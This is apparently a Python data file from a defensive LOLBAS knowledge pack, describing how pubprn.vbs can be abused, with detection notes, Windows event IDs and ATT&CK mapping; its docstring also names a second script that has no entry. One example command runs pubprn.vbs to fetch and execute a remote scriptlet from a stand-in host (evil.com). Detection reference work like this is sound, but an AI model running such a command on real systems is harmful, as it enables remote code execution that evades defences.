"""
GhostRoute — LOLBAS Scripts Dictionary (pubprn.vbs, SyncAppvPublishingServer.vbs)
"""

from __future__ import annotations

from knowledge_packs.lolbas.models import (
    AttackMapping,
    LolbasCommandExample,
    LolbasEntry,
    OSSEMMapping,
    WindowsEventMapping,
)

ENTRIES = {
    "pubprn.vbs": LolbasEntry(
        name="pubprn.vbs",
        display_name="Publish Printer Script",
        aliases=["pubprn"],
        executable_path="C:\\Windows\\System32\\Printing_Admin_Scripts\\en-US\\pubprn.vbs",
        type="script",
        supported_platforms=["Windows 10", "Windows 11"],
        description="Microsoft signed VBScript print utility script. Adversaries abuse it to execute malicious scriptlet XMLs.",
        categories=["Signed Scripts"],
        capabilities=["Execution"],
        commands=[
            LolbasCommandExample(
                command="cscript.exe C:\\Windows\\System32\\Printing_Admin_Scripts\\en-US\\pubprn.vbs 127.0.0.1 script:http://evil.com/payload.sct",
                description="Execute remote XML scriptlet using pubprn.vbs printer connection parameters."
            )
        ],
        common_abuse_patterns=[
            "Abusing print administration script parameters to download and load remote sct payloads."
        ],
        detection_notes=[
            "Monitor cscript.exe or wscript.exe executing pubprn.vbs containing HTTP/HTTPS parameters."
        ],
        references=["https://lolbas-project.github.io/lolbas/Scripts/Pubprn/"],
        windows_events=[
            WindowsEventMapping(event_ids=["4688", "1"], description="Script execution command lines")
        ],
        ossem=OSSEMMapping(
            mapped_fields={
                "CommandLine": "process.command_line",
            }
        ),
        attack=AttackMapping(
            techniques=["T1216"],
            tactics=["Defense Evasion"],
            data_source="Command",
            data_component="Command Execution"
        )
    )
}
